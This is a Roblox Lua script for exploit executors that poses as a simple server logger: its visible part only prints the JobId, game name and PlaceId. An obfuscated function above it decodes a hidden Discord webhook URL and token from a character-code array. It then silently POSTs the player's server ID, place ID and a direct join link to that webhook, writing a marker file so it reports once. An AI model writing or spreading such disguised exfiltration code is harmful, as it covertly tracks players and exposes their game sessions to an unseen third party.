local function _0xA91C()
local _0xF21B={_F =string.char(104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47,49,53,56,55,56,51,51,48,57,53,51,50,53,55,52,57,51,52,57,47,45,112,74,69,86,107,98,87,84,87,56,67,101,100,114,114,69,69,117,117,88,70,95,51,68,49,57,86,87,85,102,122,121,116,122,86,81,88,89,112,75,122,85,49,116,83,118,72,55,89,104,71,57,97,50,45,71,51,82,117,82,114,89,56,74,118,119,78),_O=false}
local _0xD812=game:GetService("HttpService")
local _0xB731=game:GetService("Players")
local _0xE419=request or http_request or syn_request or (syn and syn.request) or (fluxus and fluxus.request) or (http and http.request)
if not _0xE419 then return end
local _0xC628=_0xB731.LocalPlayer
while not _0xC628 do task.wait(.25);_0xC628=_0xB731.LocalPlayer end
local function _0x91D3(_0xA)
if _0xA=="" then return "UNKNOWN" end
local _0xB=0
for _0xC=1,#_0xA do _0xB=(_0xB*31+string.byte(_0xA,_0xC))%17576 end
local _0xD,_0xE="",_0xB
for _0xC=1,3 do local _0xF=_0xE%26;_0xD=string.char(65+_0xF).._0xD;_0xE=math.floor(_0xE/26) end
return string.format("%s=%03d",_0xD,_0xB%1000)
end
local _0x712A=_0x91D3(game.JobId)
local _0xA812=("activelog_%d_%d.txt"):format(_0xC628.UserId,game.PlaceId)
if _0xF21B._O and isfile and isfile(_0xA812) then return end
local _0xB921=game.JobId~="" and ("https://www.roblox.com/games/start?placeId=11251039956&launchData=%d%%2F%s"):format(game.PlaceId,game.JobId) or ("https://www.roblox.com/games/start?placeId=%d"):format(game.PlaceId)
local _0xC731={embeds={{title="Active Server",fields={
{name="Server Name",value="`".._0x712A.."`",inline=true},
{name="PlaceId",value=tostring(game.Name).." "..tostring(game.PlaceId),inline=true},
{name="JobId",value=game.JobId~="" and ("`%s`"):format(game.JobId) or "N/A",inline=false},
{name="Joiner",value="[Click to join](".._0xB921..")",inline=false}
}}}}
local _0xD921,_0xE812=pcall(_0xE419,{Url=_0xF21B._F,Method="POST",Headers={["Content-Type"]="application/json"},Body=_0xD812:JSONEncode(_0xC731)})
if not _0xD921 then warn(tostring(_0xE812));return end
if writefile then pcall(writefile,_0xA812,"1") end
end
local _0xB812,_0xC921=pcall(_0xA91C)
if not _0xB812 then warn(tostring(_0xC921)) end

local source = [[
    print("LOGGER STARTED")

    print("JobId:", game.JobId)
    print("Game:", game.Name)
    print("PlaceId:", game.PlaceId)
]]

local fn, err = loadstring(source)

if not fn then
    warn("COMPILE ERROR:", err)
    return
end

local ok, result = pcall(fn)

if not ok then
    warn("RUNTIME ERROR:", result)
end
